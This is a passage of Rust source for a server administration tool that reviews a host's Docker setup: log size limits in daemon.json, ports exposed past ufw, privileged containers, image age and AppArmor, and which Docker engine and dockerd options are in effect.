/*
 * Copyright (c) 2026.
 * Created by Andy Pangaribuan
 *
 * This product is protected by copyright and distributed under
 * licenses restricting copying, distribution and decompilation.
 * All Rights Reserved.
 */

//! `sq linux docker` — container log size limits (daemon.json log-opts), log cleanup, how old the images are, what
//! containers expose, what they may do to this server, and where their data is.
//!
//! Docker's default `json-file` log driver keeps every line forever, a classic way to fill a VPS disk.
//! `update` merges `max-size` / `max-file` into daemon.json (other keys are kept). The limits only apply to
//! containers created afterwards, so review lists containers that still log without a limit.
//!
//! dockerd refuses to start when daemon.json sets something its command line sets too. So sq reads the options of the
//! unit, its drop-ins and /etc/default/docker, never writes one of those into the file, and has `dockerd --validate`
//! check the file together with them.
//!
//! Which Docker: the snap, rootless Docker and Podman's `docker` command keep their settings elsewhere (`Engine`).
//!
//! Exposure: Docker publishes ports (`-p 5432:5432`) through its own iptables rules, ahead of ufw, so a port
//! published on all interfaces is open to the internet whatever ufw says. Review lists them one by one
//! (databases and internal services fail), plus privileged containers, dangerous capabilities, host folders a
//! container can write to, mounted Docker sockets, host networking, a Docker API on TCP, and the `docker` group (root
//! without a password). `update --bind local` makes ports published without an address stay on this host: daemon.json
//! `"ip": "127.0.0.1"` covers the default bridge (`docker run`), `default-network-opts` (Docker 24+) the bridge
//! networks created afterwards, which is what compose uses. A network that exists keeps the address it was created with.
//!
//! Each public port is matched to its entry in the compose file (`com.docker.compose.project.config_files`), so the
//! warning shows the line to change. A port that is public on purpose ends that line with `# sq-firewall-exception`
//! (or, for `docker run`, has the label `sq-firewall-exception=<port>`): it is then listed as a note, not a warning.
//!
//! Data: most of this is fixed by creating a container again, which can lose what it stored. Named volumes and host
//! folders stay; a volume without a name is taken over by `docker compose up`, but not by a new `docker run` or after
//! `docker compose down`. Wherever sq gives that advice, it names the containers it would hurt and how to keep the data.
//!
//! Images: `sq linux updates` patches Debian, but a container keeps the image it was created with. Review lists the
//! running containers whose image was built more than 6 months ago (no fixes since, for the software in it and for
//! the system underneath), and the ones that still run an old image although a newer one (pulled or built) is here.
//!
//! AppArmor: when the host has it, Docker puts every container under its `docker-default` profile. Review says when
//! Docker doesn't use it although the kernel has it on, and which containers switched it off for themselves.

use super::apparmor;
use super::firewall::{self, Listener};
use super::history;
use super::proc;
use super::root_shell::Answer;
use super::sys::{self, Finding, PromptSpec, ValueKind};
use super::users;
use crate::{color, util};
use serde_json::{Map, Value};
use std::collections::BTreeMap;
use std::path::Path;
use std::sync::OnceLock;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

/// The settings of the system's Docker. The snap and rootless Docker have a file of their own (`config_path`).
pub const DAEMON_JSON: &str = "/etc/docker/daemon.json";
const SNAP_JSON: &str = "/var/snap/docker/current/config/daemon.json";
const CMD: &str = "sq linux docker";
const FIX_UPDATE: &str = "sq linux docker update";
const FIX_CLEAN: &str = "sq linux docker clean";
const FIX_BIND: &str = "sq linux docker update --bind local";
const DEFAULT_MAX_SIZE: &str = "10M";
const DEFAULT_MAX_FILE: &str = "3";
const DEFAULT_TRUNCATE: &str = "100M";
const YES_NO: &[&str] = &["yes", "no"];
const BIND_CHOICES: &[&str] = &["all", "local"];
/// daemon.json `"ip"` for `--bind local`.
const LOCAL_BIND: &str = "127.0.0.1";
const ALL_BIND: &str = "0.0.0.0";
/// Every IPv6 address, as a published port writes it.
const ALL_BIND_V6: &str = "[::]";
/// The bridge driver option behind `"ip"`: in daemon.json `default-network-opts` it is the default for new networks.
const NET_BIND_OPT: &str = "com.docker.network.bridge.host_binding_ipv4";
/// `default-network-opts` is read (and honoured) from this Docker version on; older daemons refuse to start with it.
const NETWORK_OPTS_SINCE: (u32, u32) = (24, 0);
/// From this version on an empty daemon.json means "no settings", and `docker logs` trusts the size it remembers
/// instead of the size the log file has (see `log_hangs`).
const DOCKER_23: (u32, u32) = (23, 0);
/// The oldest major version of Docker's own packages that still gets fixes: Docker maintains the newest one only
/// (moby's BRANCHES-AND-TAGS.md; 28 ended in May 2026).
const CE_MAINTAINED_SINCE: u32 = 29;
/// The keys of daemon.json that `update` writes.
const OUR_KEYS: &[&str] = &["log-opts", "ip", "default-network-opts"];
const UNREADABLE: &str = "unreadable without root";
const DAY: i64 = 86_400;

/// Ports of databases, caches, brokers and control APIs: never meant to face the internet.
const INTERNAL_PORTS: &[(u16, &str)] = &[
    (111, "rpcbind"),
    (1433, "sql server"),
    (1521, "oracle"),
    (2049, "nfs"),
    (2181, "zookeeper"),
    (2375, "docker api"),
    (2376, "docker api"),
    (2379, "etcd"),
    (3306, "mysql"),
    (4222, "nats"),
    (5432, "postgres"),
    (5672, "rabbitmq"),
    (5984, "couchdb"),
    (6379, "redis"),
    (6443, "kubernetes api"),
    (7687, "neo4j"),
    (8086, "influxdb"),
    (8500, "consul"),
    (9042, "cassandra"),
    (9092, "kafka"),
    (9200, "elasticsearch"),
    (9300, "elasticsearch"),
    (10250, "kubelet"),
    (11211, "memcached"),
    (15672, "rabbitmq admin"),
    (26257, "cockroachdb"),
    (27017, "mongodb"),
];
const WEB_PORTS: &[u16] = &[80, 443];

pub fn installed() -> bool {
    sys::command_exists("dockerd") || sys::command_exists("docker")
}

/// Where the `docker` command of this user connects to, when that was changed (`DOCKER_HOST`, a docker context).
/// Empty: the socket of the system's Docker.
fn endpoint() -> &'static str {
    static ONCE: OnceLock<String> = OnceLock::new();
    ONCE.get_or_init(|| {
        if cfg!(test) {
            // whoever runs the tests may have Docker Desktop, or a context for another server
            return String::new();
        }
        let var = |name: &str| std::env::var(name).ok().filter(|v| !v.is_empty());
        if let Some(host) = var("DOCKER_HOST") {
            return host;
        }
        let folder = var("DOCKER_CONFIG").unwrap_or_else(|| format!("{}/.docker", var("HOME").unwrap_or_default()));
        let config = std::fs::read_to_string(format!("{}/config.json", folder)).unwrap_or_default();
        let current = || serde_json::from_str::<Value>(&config).ok()?["currentContext"].as_str().map(String::from);
        match var("DOCKER_CONTEXT").or_else(current).as_deref() {
            None | Some("" | "default") => String::new(),
            Some(_) => {
                let out = util::exec("docker context inspect --format '{{.Endpoints.docker.Host}}' 2>/dev/null", false, false).1;
                out.trim().to_string()
            }
        }
    })
}

/// Whose Docker the `docker` command of this user reaches.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LeadsTo {
    /// The socket of the system's Docker: the one `sudo docker` asks too.
    System,
    /// The rootless Docker, or the Podman, of this user.
    Own,
    /// Another machine, a virtual one (Docker Desktop, Rancher Desktop), a second dockerd, or whatever is behind a port that
    /// ssh forwards. The files of this server say nothing about it, and `sudo docker` asks the system's one: what is listed
    /// must never come from here when the command that follows goes there.
    Elsewhere,
}

/// `uid` asks on the machine `here`; `says`: what the Docker behind `endpoint` tells about itself, asked only when the
/// address does not settle it.
fn leads_to(endpoint: &str, uid: u32, here: &str, says: &dyn Fn() -> Option<DaemonInfo>) -> LeadsTo {
    if endpoint.is_empty() {
        return LeadsTo::System;
    }
    // `tcp://localhost:2375` too: that is the system's Docker, which gives the same answers on its socket, or a forwarded port
    let Some(path) = endpoint.strip_prefix("unix://") else {
        return LeadsTo::Elsewhere;
    };
    let real = |path: &str| std::fs::canonicalize(path).ok();
    if matches!(path, "" | "/var/run/docker.sock" | "/run/docker.sock") || real(path).is_some_and(|p| Some(p) == real("/run/docker.sock")) {
        return LeadsTo::System;
    }
    let of_root = matches!(path, "/run/podman/podman.sock" | "/var/run/podman/podman.sock");
    if path.starts_with(&format!("/run/user/{}/", uid)) || of_root {
        return LeadsTo::Own;
    }
    // started by hand, its socket is where that was asked for. One in a virtual machine can be rootless too
    match says() {
        Some(info) if uid != 0 && info.has("rootless") && info.host == here => LeadsTo::Own,
        _ => LeadsTo::Elsewhere,
    }
}

fn my_docker() -> LeadsTo {
    static ONCE: OnceLock<LeadsTo> = OnceLock::new();
    *ONCE.get_or_init(|| {
        // SAFETY: geteuid has no preconditions and cannot fail
        let uid = unsafe { libc::geteuid() };
        let here = std::fs::read_to_string("/proc/sys/kernel/hostname").unwrap_or_default();
        leads_to(endpoint(), uid, here.trim(), &|| {
            let cmd = format!("timeout -k 3 {} docker info --format '{{{{json .}}}}' 2>/dev/null", PATIENCE);
            parse_info(&util::capture(&cmd).ok()?.stdout)
        })
    })
}

/// Where the `docker` command of this user leads when that is not a Docker sq looks at: `ssh://admin@db1`,
/// `unix:///home/ann/.docker/desktop/docker.sock`.
fn elsewhere() -> Option<String> {
    (my_docker() == LeadsTo::Elsewhere).then(|| util::printable(endpoint(), 200))
}

/// What comes before `docker` to reach the Docker of this server.
fn this_docker() -> &'static str {
    if my_docker() == LeadsTo::Elsewhere { "DOCKER_HOST=unix:///var/run/docker.sock " } else { "" }
}

/// The same as an option of `docker`: sudo takes no variable for a command unless its rules allow that.
fn this_socket() -> &'static str {
    if my_docker() == LeadsTo::Elsewhere { "-H unix:///var/run/docker.sock " } else { "" }
}

/// Docker is stopped, but systemd holds its socket and starts it for the first command that talks to it: reading must
/// not start what someone stopped.
fn asleep() -> bool {
    static AWAKE: AtomicBool = AtomicBool::new(false);
    if AWAKE.load(Ordering::Relaxed) {
        return false;
    }
    let asleep = my_docker() != LeadsTo::Own && sys::unit_active("docker.socket") && !sys::unit_active("docker.service");
    AWAKE.store(!asleep, Ordering::Relaxed);
    asleep
}

/// How long an answer of Docker may take, in seconds. One that hangs (a dead disk, a container it can't get rid of) would
/// hold up the whole review, which prints only at its end, and the daily run of `sq linux watch`.
const PATIENCE: u32 = 20;
/// `docker system df` measures every container and volume: minutes on a big server.
const PATIENCE_DF: u32 = 100;

/// A question to Docker ran into its time limit.
static SILENT: AtomicBool = AtomicBool::new(false);

/// Docker did not answer in time: nothing asks it again in this run.
pub fn is_silent() -> bool {
    SILENT.load(Ordering::Relaxed)
}

/// Something may have changed since: Docker is asked again, even when it was silent.
pub fn ask_again() {
    SILENT.store(false, Ordering::Relaxed);
}

/// `docker <args>` with a time limit: exit code 124 when that was reached. `partly`: the exit code says nothing about what
/// was printed (`docker inspect` prints what it found and fails for the rest).
fn question(args: &str, seconds: u32, partly: bool) -> String {
    let rest = if partly { "; case $? in 124 | 137) exit 124 ;; *) exit 0 ;; esac" } else { "" };
    format!("{}timeout -k 3 {} docker {}{}", this_docker(), seconds, args, rest)
}

/// Ask Docker something: as this user first (docker group, rootless Docker), then as root when that needs no password.
/// `good`: this output is an answer. `None` as well when it takes longer than `seconds`.
fn ask(args: &str, seconds: u32, partly: bool, good: &dyn Fn(&str) -> bool) -> Option<String> {
    if is_silent() || asleep() || !sys::command_exists("docker") {
        return None;
    }
    let cmd = question(args, seconds, partly);
    let own = util::capture(&format!("({}) 2>/dev/null", cmd)).ok();
    let mut late = own.as_ref().is_some_and(|o| matches!(o.code, 124 | 137));
    if let Some(answer) = own.filter(|o| o.code == 0 && good(&o.stdout)) {
        return Some(answer.stdout);
    }
    // whoever has to wait for Docker waits as root too
    if !late {
        match sys::read_as_root(&cmd) {
            Some(Answer::Done(out)) if good(&out) => return Some(out),
            Some(Answer::GaveUp) => late = true,
            _ => {}
        }
    }
    // `docker system df` can be slow while everything else works
    if late && seconds == PATIENCE {
        SILENT.store(true, Ordering::Relaxed);
    }
    None
}

/// What a docker command prints.
fn docker_out(args: &str) -> Option<String> {
    ask(args, PATIENCE, false, &|_| true)
}

// ---------------------------------------------------------------------------------------------------------------------
// Which Docker answers
// ---------------------------------------------------------------------------------------------------------------------

/// The engine behind the `docker` command. Each keeps its settings somewhere else: judging one by the files of another
/// gives wrong answers, and changing them would change nothing.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub enum Engine {
    /// The system's dockerd: Docker's packages, the distribution's, or a static binary.
    #[default]
    System,
    /// Ubuntu's `docker` snap.
    Snap,
    /// dockerd of an ordinary user (`dockerd-rootless.sh`): root in its containers is that user outside.
    Rootless,
    /// Podman behind the `docker` command (package podman-docker) or behind Docker's socket.
    Podman,
}

impl Engine {
    /// The command that makes the daemon read its settings again.
    fn restart_cmd(self, systemd: bool) -> String {
        match self {
            Engine::Snap => sys::sudo("snap restart docker.dockerd"),
            Engine::Rootless => "systemctl --user restart docker".to_string(),
            _ if systemd => sys::sudo("systemctl restart docker"),
            _ => sys::sudo("service docker restart"),
        }
    }

    /// A docker command that reaches this engine: root asks the system's one, never that of a user or of another machine.
    fn cli(self, args: &str) -> String {
        match self {
            Engine::Rootless => format!("docker {}", args),
            // Podman takes no notice of DOCKER_HOST, and would look for a Podman behind that socket
            Engine::Podman => sys::sudo(&format!("docker {}", args)),
            _ => sys::sudo(&format!("docker {}{}", this_socket(), args)),
        }
    }

    /// Deletes stopped containers, unused networks, every image no container uses and all build cache; volumes are kept.
    pub fn prune(self) -> String {
        self.cli("system prune -a -f")
    }
}

/// The `docker` command of this server as somebody has to type it: `sudo docker`, or `docker` for a rootless one.
pub fn command() -> String {
    settings().engine.cli("").trim_end().to_string()
}

/// What the daemon says about itself (`docker info`).
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct DaemonInfo {
    /// `29.10.2`, `20.10.24+dfsg1`.
    pub version: String,
    /// The daemon that runs has live-restore on, whatever daemon.json says by now.
    pub live_restore: bool,
    /// Host name of the machine it runs on.
    pub host: String,
    pub root_dir: String,
    /// `name=apparmor`, `name=seccomp,profile=builtin`, `name=rootless`; `None`: it didn't say.
    pub security: Option<Vec<String>>,
    pub swarm: bool,
    /// This Swarm node knows every service (a worker only knows the containers it runs).
    pub swarm_manager: bool,
    pub podman: bool,
}

impl DaemonInfo {
    pub fn has(&self, option: &str) -> bool {
        self.security.iter().flatten().any(|o| o.split(',').next() == Some(&format!("name={}", option)))
    }

    /// `20.10.24+dfsg1` → (20, 10).
    pub fn number(&self) -> Option<(u32, u32)> {
        version_number(&self.version)
    }
}

/// `29.10.2`, `26.1.5+dfsg1`, `20.10.24-1` → (major, minor).
pub fn version_number(text: &str) -> Option<(u32, u32)> {
    let mut numbers = text.trim().split('.').map(|part| {
        let digits: String = part.chars().take_while(char::is_ascii_digit).collect();
        digits.parse::<u32>().ok()
    });
    Some((numbers.next()??, numbers.next().flatten().unwrap_or(0)))
}

/// `docker info --format '{{json .}}'`. `None` without a server version: before Docker 28 the command ends with
/// exit code 0 and the client's half of the answer when no daemon can be reached.
pub fn parse_info(out: &str) -> Option<DaemonInfo> {
    let v: Value = serde_json::from_str(out.trim()).ok()?;
    let text = clean;
    // Podman's own `info` (the podman-docker script hands the command over as it is)
    if v["host"].is_object() && v["version"]["Version"].is_string() {
        let security = &v["host"]["security"];
        let options = [("apparmorEnabled", "name=apparmor"), ("rootless", "name=rootless")];
        return Some(DaemonInfo {
            version: text(&v["version"]["Version"]),
            host: text(&v["host"]["hostname"]),
            root_dir: text(&v["store"]["graphRoot"]),
            security: Some(options.iter().filter(|(k, _)| security[k].as_bool() == Some(true)).map(|(_, o)| o.to_string()).collect()),
            podman: true,
            ..Default::default()
        });
    }
    let version = text(&v["ServerVersion"]);
    version_number(&version)?;
    let root_dir = text(&v["DockerRootDir"]);
    Some(DaemonInfo {
        version,
        live_restore: v["LiveRestoreEnabled"].as_bool().unwrap_or(false),
        host: text(&v["Name"]),
        security: v["SecurityOptions"].as_array().map(|l| l.iter().map(clean).collect()),
        swarm: v["Swarm"]["LocalNodeState"].as_str() == Some("active"),
        swarm_manager: v["Swarm"]["ControlAvailable"].as_bool().unwrap_or(false),
        // Podman's imitation of Docker's API keeps its containers in containers/storage
        podman: root_dir.ends_with("containers/storage"),
        root_dir,
    })
}

/// `docker info`, asked once per run: as this user first, then as root.
pub fn daemon_info() -> Option<&'static DaemonInfo> {
    static INFO_ONCE: OnceLock<DaemonInfo> = OnceLock::new();
    if let Some(known) = INFO_ONCE.get() {
        return Some(known);
    }
    // before Docker 28 the exit code says nothing: see `parse_info`
    let info = parse_info(&ask("info --format '{{json .}}'", PATIENCE, true, &|out| parse_info(out).is_some())?)?;
    Some(INFO_ONCE.get_or_init(|| info))
}

/// The engine, from what the daemon said, or from the `docker` command when it said nothing: `podman_cli`, it is
/// Podman's script; `snap_cli`, it belongs to the snap.
pub fn engine_of(info: Option<&DaemonInfo>, podman_cli: bool, snap_cli: bool) -> Engine {
    match info {
        Some(i) if i.podman => Engine::Podman,
        Some(i) if i.has("rootless") => Engine::Rootless,
        Some(i) if i.root_dir.starts_with("/var/snap/docker/") => Engine::Snap,
        // the snap can keep its data elsewhere (snap set docker data-root=…), but never where the packages do
        Some(i) if snap_cli && i.root_dir != "/var/lib/docker" => Engine::Snap,
        Some(_) => Engine::System,
        None if podman_cli => Engine::Podman,
        None if snap_cli => Engine::Snap,
        None => Engine::System,
    }
}

/// sq runs in a container that has the socket of the Docker outside: none of that machine's files are here.
fn is_outside(info: &DaemonInfo) -> bool {
    let here = std::fs::read_to_string("/proc/sys/kernel/hostname").unwrap_or_default();
    info.host != here.trim() && !Path::new(&info.root_dir).exists()
}

/// A Docker (or a Podman behind its command) of this server, whether it runs now or not. The `docker` command alone is
/// none.
pub fn on_this_server() -> bool {
    let data = ["/var/lib/docker", "/var/snap/docker"].iter().any(|dir| Path::new(dir).is_dir());
    daemon_info().map_or(data || sys::command_exists("dockerd"), |info| !is_outside(info))
}

/// The `docker` command of this user talks to a rootless Docker (or Podman), and the containers of the system's own one
/// run next to it: those can't be seen from here.
pub fn system_too() -> bool {
    match settings().engine {
        Engine::Rootless => sys::unit_active("docker.service"),
        // no daemon to ask for: each container that runs has a conmon that watches it
        Engine::Podman => rootless_podman(daemon_info()) && processes_named("conmon").iter().any(|(_, uid)| *uid == 0),
        _ => false,
    }
}

/// What `system_too` found next to this engine.
fn other_engine(engine: Engine) -> &'static str {
    if engine == Engine::Podman { "root's own Podman containers" } else { "the system's own Docker" }
}

/// `elsewhere_note` as a line above what sq asks or lists.
pub fn elsewhere_lines() -> Vec<String> {
    elsewhere().map(|place| sys::bullet(0, &color::gray("·"), &elsewhere_note(&place))).unwrap_or_default()
}

/// Every docker command that is typed by hand goes elsewhere, and so do the ones sq prints without sudo.
fn elsewhere_note(place: &str) -> String {
    format!(
        "the docker command of this account leads to another Docker ({}), which is not looked at: this is about the system's own. \
         So that the docker commands named here reach it: export DOCKER_HOST=unix:///var/run/docker.sock",
        place
    )
}

fn load_engine() -> Engine {
    let cli = sys::find_bin("docker").and_then(|p| std::fs::canonicalize(p).ok()).unwrap_or_default();
    let snap_cli = cli == Path::new("/usr/bin/snap") || cli.starts_with("/snap");
    let info = daemon_info();
    let podman_cli = info.is_none() && util::exec("docker --version 2>/dev/null", false, false).1.contains("podman");
    engine_of(info, podman_cli, snap_cli)
}

/// The file with the settings of this engine; empty when it has none that sq knows (Podman).
fn config_path(engine: Engine, dockerd: &Dockerd) -> String {
    match engine {
        Engine::System => dockerd.next.iter().find(|f| f.name == "config-file").map_or(DAEMON_JSON.to_string(), |f| f.value.clone()),
        Engine::Snap => SNAP_JSON.to_string(),
        Engine::Rootless => {
            let var = |name: &str| std::env::var(name).ok().filter(|v| v.starts_with('/'));
            let base = var("XDG_CONFIG_HOME").unwrap_or_else(|| format!("{}/.config", var("HOME").unwrap_or_default()));
            format!("{}/docker/daemon.json", base)
        }
        Engine::Podman => String::new(),
    }
}

// ---------------------------------------------------------------------------------------------------------------------
// The options dockerd is started with
// ---------------------------------------------------------------------------------------------------------------------

/// One option on dockerd's command line. Docker does not start when daemon.json sets the same thing.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DaemonFlag {
    /// What daemon.json calls it: `--log-opt` is `log-opts` there.
    pub key: String,
    /// The long name without dashes.
    pub name: String,
    pub value: String,
    /// The file that sets it, or "the command line of the running dockerd".
    pub from: String,
}

impl DaemonFlag {
    /// `--log-opt max-size=5m`, `--iptables=false`
    fn option(&self) -> String {
        match self.value.as_str() {
            "" => format!("--{}", self.name),
            value if BOOL_FLAGS.contains(&self.name.as_str()) => format!("--{}={}", self.name, value),
            value => format!("--{} {}", self.name, value),
        }
    }

    /// `--log-opt max-size=5m in /etc/default/docker`
    fn describe(&self) -> String {
        format!("{} in {}", self.option(), self.from)
    }
}

/// How the system's dockerd is started.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Dockerd {
    /// The options of the next start: what the unit, its drop-ins and environment files say on disk now.
    pub next: Vec<DaemonFlag>,
    /// Options only the running dockerd has: the unit was changed since, or a script starts it.
    pub only_running: Vec<DaemonFlag>,
    /// The words after `dockerd` at the next start.
    pub args: Vec<String>,
    pub pid: Option<u32>,
    /// `next` is what Docker will get. Not so when it is stopped and something starts it that sq can't look into (a
    /// script in the unit, no unit at all).
    pub known: bool,
}

impl Dockerd {
    /// The option that sets this daemon.json key on the command line.
    fn sets(&self, key: &str) -> Option<&DaemonFlag> {
        self.next.iter().chain(&self.only_running).find(|f| f.key == key)
    }
}

/// Options of dockerd without a separate value: `--iptables=false`, never `--iptables false` (dockerd --help of
/// Docker 20.10 to 29).
const BOOL_FLAGS: &[&str] = &[
    "allow-direct-routing",
    "cri-containerd",
    "debug",
    "experimental",
    "help",
    "icc",
    "init",
    "ip-forward",
    "ip-forward-no-drop",
    "ip-masq",
    "ip6tables",
    "iptables",
    "ipv6",
    "live-restore",
    "no-new-privileges",
    "raw-logs",
    "rootless",
    "selinux-enabled",
    "tls",
    "tlsverify",
    "userland-proxy",
    "validate",
    "version",
];

/// The daemon.json key of an option: the ones that can be given more than once have a plural there.
fn json_key(name: &str) -> &str {
    match name {
        "host" => "hosts",
        "log-opt" => "log-opts",
        "default-network-opt" => "default-network-opts",
        "registry-mirror" => "registry-mirrors",
        "insecure-registry" => "insecure-registries",
        "storage-opt" => "storage-opts",
        "authorization-plugin" => "authorization-plugins",
        "exec-opt" => "exec-opts",
        "feature" => "features",
        "dns-opt" => "dns-opts",
        "label" => "labels",
        "node-generic-resource" => "node-generic-resources",
        "cdi-spec-dir" => "cdi-spec-dirs",
        "add-runtime" => "runtimes",
        "default-ulimit" => "default-ulimits",
        "default-address-pool" => "default-address-pools",
        "host-gateway-ip" => "host-gateway-ips",
        other => other,
    }
}

/// The options among the words of a dockerd command line, each word with the place it comes from.
pub fn parse_flags(words: &[(String, String)]) -> Vec<DaemonFlag> {
    let short = |c: char| match c {
        'H' => "host",
        'D' => "debug",
        'l' => "log-level",
        'G' => "group",
        'b' => "bridge",
        's' => "storage-driver",
        'p' => "pidfile",
        'g' => "data-root",
        _ => "",
    };
    let mut out = Vec::new();
    let mut rest = words.iter().peekable();
    while let Some((word, from)) = rest.next() {
        let (name, value) = match word.strip_prefix("--") {
            Some("") | None if !word.starts_with('-') || word.len() < 2 || word == "--" => continue,
            Some(long) => match long.split_once('=') {
                Some((n, v)) => (n.to_string(), Some(v.to_string())),
                None => (long.to_string(), None),
            },
            // `-H fd://`, `-Hfd://`, `-H=fd://`
            None => {
                let mut chars = word[1..].chars();
                let name = chars.next().map(short).unwrap_or_default().to_string();
                let value = chars.as_str().trim_start_matches('=');
                (name, (!value.is_empty()).then(|| value.to_string()))
            }
        };
        if name.is_empty() {
            continue;
        }
        let value = match value {
            Some(v) => v,
            None if BOOL_FLAGS.contains(&name.as_str()) => String::new(),
            None => rest.next_if(|(w, _)| !w.starts_with("--")).map(|(w, _)| w.clone()).unwrap_or_default(),
        };
        out.push(DaemonFlag { key: json_key(&name).to_string(), name, value, from: from.clone() });
    }
    out
}

/// The words of a command line in a systemd unit or an environment file: separated by spaces, quotes removed.
fn split_words(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut word: Option<String> = None;
    let mut quote = None;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        match (c, quote) {
            (c, Some(q)) if c == q => quote = None,
            ('\\', q) if q != Some('\'') => word.get_or_insert_default().extend(chars.next()),
            (c, Some(_)) => word.get_or_insert_default().push(c),
            ('"' | '\'', None) => {
                quote = Some(c);
                word.get_or_insert_default();
            }
            (c, None) if c.is_whitespace() => out.extend(word.take()),
            (c, None) => word.get_or_insert_default().push(c),
        }
    }
    out.extend(word);
    out
}

/// `KEY=value` lines (an environment file).
fn env_lines(text: &str) -> Vec<(String, String)> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.starts_with(['#', ';']))
        .filter_map(|l| l.split_once('='))
        .map(|(k, v)| (k.trim().to_string(), v.trim().trim_matches(['"', '\'']).to_string()))
        .collect()
}

/// `systemctl cat docker.service` → the command of its next start, word by word, each with the file that sets it. The
/// files on disk count, not what systemd has loaded: they decide at the next reboot. `read` reads an environment file.
pub fn unit_command(cat: &str, read: &dyn Fn(&str) -> Option<String>) -> Vec<(String, String)> {
    let mut file = String::new();
    let mut exec: Option<(String, String)> = None;
    // (name, value, file): an environment file wins over Environment=, the last one over the others
    let mut env: Vec<(String, String, String)> = Vec::new();
    let mut env_files: Vec<String> = Vec::new();
    let mut joined = String::new();
    for line in cat.lines() {
        // every file starts with its path as a comment: `# /etc/systemd/system/docker.service.d/override.conf`
        if let Some(path) = line.strip_prefix("# /")
            && (path.ends_with(".conf") || path.ends_with(".service"))
            && !path.contains(' ')
        {
            file = format!("/{}", path);
            continue;
        }
        if line.trim_start().starts_with(['#', ';']) {
            continue;
        }
        if let Some(part) = line.strip_suffix('\\') {
            joined.push_str(part);
            joined.push(' ');
            continue;
        }
        joined.push_str(line);
        let whole = std::mem::take(&mut joined);
        let Some((key, value)) = whole.split_once('=') else {
            continue;
        };
        let value = value.trim();
        match key.trim() {
            // an empty value drops what the files before it said
            "ExecStart" if value.is_empty() => exec = None,
            "ExecStart" => exec = Some((value.trim_start_matches(['-', '@', ':', '+', '!']).to_string(), file.clone())),
            "Environment" if value.is_empty() => env.clear(),
            "Environment" => {
                env.extend(split_words(value).iter().filter_map(|w| w.split_once('=')).map(|(k, v)| (k.into(), v.into(), file.clone())));
            }
            "EnvironmentFile" if value.is_empty() => env_files.clear(),
            "EnvironmentFile" => env_files.push(value.trim_start_matches('-').to_string()),
            _ => {}
        }
    }
    for path in env_files {
        env.extend(read(&path).iter().flat_map(|t| env_lines(t)).map(|(k, v)| (k, v, path.clone())));
    }
    let Some((line, unit)) = exec else {
        return Vec::new();
    };
    let var = |name: &str| env.iter().rev().find(|(k, ..)| k == name);
    let mut out = Vec::new();
    for word in split_words(&line) {
        match word.strip_prefix('$') {
            // `$DOCKER_OPTS` alone: as many words as it has, also none
            Some(name) if !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') => {
                if let Some((_, value, from)) = var(name) {
                    out.extend(split_words(value).into_iter().map(|w| (w, from.clone())));
                }
            }
            _ => {
                let mut whole = word.clone();
                for (k, v, _) in env.iter().rev() {
                    whole = whole.replace(&format!("${{{}}}", k), v);
                }
                out.push((whole, unit.clone()));
            }
        }
    }
    out
}

/// (real user id, number of PID namespaces the process is in) from /proc/<pid>/status. More than one: it runs in a
/// container, like the dockerd of Docker-in-Docker.
fn process_owner(status: &str) -> Option<(u32, usize)> {
    let field = |name: &str| status.lines().find_map(|l| l.strip_prefix(name)).map(|v| v.split_whitespace().collect::<Vec<_>>());
    Some((field("Uid:")?.first()?.parse().ok()?, field("NSpid:").map_or(1, |v| v.len())))
}

fn read_proc(pid: u32, file: &str) -> String {
    std::fs::read(format!("/proc/{}/{}", pid, file)).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default()
}

/// The dockerd with this command line serves the usual socket, where the `docker` command looks for it: another one, with
/// a socket and settings of its own, can run next to the system's.
fn on_the_usual_socket(cmdline: &[String]) -> bool {
    let words: Vec<(String, String)> = cmdline.iter().map(|w| (w.clone(), String::new())).collect();
    let flags = parse_flags(&words);
    let mut hosts = flags.iter().filter(|f| f.key == "hosts").map(|f| f.value.as_str()).peekable();
    let usual = |h: &str| !h.starts_with("unix://") || matches!(h, "unix://" | "unix:///var/run/docker.sock" | "unix:///run/docker.sock");
    hosts.peek().is_none() || hosts.any(usual)
}

fn cmdline_of(pid: u32) -> Vec<String> {
    read_proc(pid, "cmdline").split_terminator('\0').map(String::from).collect()
}

/// The processes of this system with that name: process id and user id, the oldest id first. `ps` also shows the ones
/// inside containers.
fn processes_named(name: &str) -> Vec<(u32, u32)> {
    let mut pids: Vec<u32> =
        std::fs::read_dir("/proc").into_iter().flatten().flatten().filter_map(|e| e.file_name().to_str()?.parse().ok()).collect();
    pids.sort();
    pids.into_iter()
        .filter(|pid| read_proc(*pid, "comm").trim() == name)
        .filter_map(|pid| process_owner(&read_proc(pid, "status")).filter(|(_, spaces)| *spaces == 1).map(|(uid, _)| (pid, uid)))
        // it has ended, and its parent has not taken note yet (common in a container without an init)
        .filter(|(pid, _)| !cmdline_of(*pid).is_empty())
        .collect()
}

fn dockerds() -> Vec<(u32, u32)> {
    processes_named("dockerd")
}

/// Users whose own rootless Docker runs here, besides the one sq looks at: the `docker` command of this user doesn't
/// reach them.
fn rootless_of_others(mine: Option<u32>) -> Vec<String> {
    let others: Vec<u32> = dockerds().into_iter().filter(|(pid, uid)| *uid != 0 && Some(*pid) != mine).map(|(_, uid)| uid).collect();
    if others.is_empty() {
        return Vec::new();
    }
    let users = sys::read_all_passwd();
    let mut names: Vec<String> =
        others.iter().map(|uid| users.iter().find(|u| u.uid == *uid).map_or(format!("user id {}", uid), |u| u.name.clone())).collect();
    names.sort();
    names.dedup();
    names
}

/// The dockerd of this engine on this server.
fn dockerd_pid(engine: Engine) -> Option<u32> {
    let unit = match engine {
        Engine::System => "docker.service",
        Engine::Snap => "snap.docker.dockerd.service",
        Engine::Rootless => "",
        Engine::Podman => return None,
    };
    if !unit.is_empty() {
        let out = util::exec(&format!("systemctl show {} -p MainPID --value 2>/dev/null", unit), false, false).1;
        // a unit can run a script that starts dockerd
        if let Some(pid) = out.trim().parse().ok().filter(|p| *p > 0 && read_proc(*p, "comm").trim() == "dockerd") {
            return Some(pid);
        }
    }
